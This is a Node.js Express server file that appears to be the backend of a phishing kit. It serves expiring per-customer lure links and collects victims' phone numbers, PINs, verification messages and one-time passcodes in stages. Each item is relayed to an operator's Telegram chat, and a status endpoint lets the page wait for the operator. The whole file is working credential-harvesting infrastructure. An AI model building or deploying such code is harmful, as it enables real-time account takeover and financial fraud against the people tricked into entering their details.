// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

// --- SERVE THE WEBSITE WITH EXPIRATION CHECK ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.get('/apply/:clientId', async (req, res) => {
    try {
        const client = await db.getClient(req.params.clientId);
        
        // Check if client exists, is approved, and hasn't expired
        if (!client || client.status !== 'APPROVED') {
            return res.send("<h1>This link is invalid or not yet approved.</h1>");
        }
        
        if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
            return res.send("<h2 style='text-align:center; margin-top:50px; font-family:sans-serif; color:red;'>⏰ This link has expired. Please contact the administrator to renew.</h2>");
        }

        res.sendFile(path.join(__dirname, 'index.html'));
    } catch (error) {
        res.status(500).send("Server Error");
    }
});

// --- API ROUTES ---
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (targetChatId) {
            try { await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true, sessionId });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

// (The /api/login, /api/verification, and /api/otp routes remain exactly the same as before)
app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }
        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.post('/api/verification', async (req, res) => {
    try {
        const { sessionId, verificationMsg } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }
        await db.updateSessionData(sessionId, { status: 'PENDING_VERIFICATION', verificationMsg });
        if (targetChatId) {
            try { await telegram.sendVerificationToTelegram(targetChatId, sessionId, { phone: session.phone, verificationMsg }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }
        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        if (targetChatId) {
            try { await telegram.sendOtpToTelegram(targetChatId, sessionId, { phone: session.phone, otp }); } catch (err) { console.log("❌ Telegram Error:", err.message); }
        }
        res.json({ success: true });
    } catch (error) { res.status(500).json({ success: false, error: error.message }); }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Session not found" });
    res.json({ status: session.status });
});

// --- TELEGRAM WEBHOOK (FOR RENDER) ---
app.post('/webhook', (req, res) => {
    telegram.processUpdate(req.body);
    res.sendStatus(200);
});

// --- START SERVER ---
const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    if (process.env.RENDER_EXTERNAL_URL) {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error(error.message); }
    } else {
        telegram.startPolling();
    }
});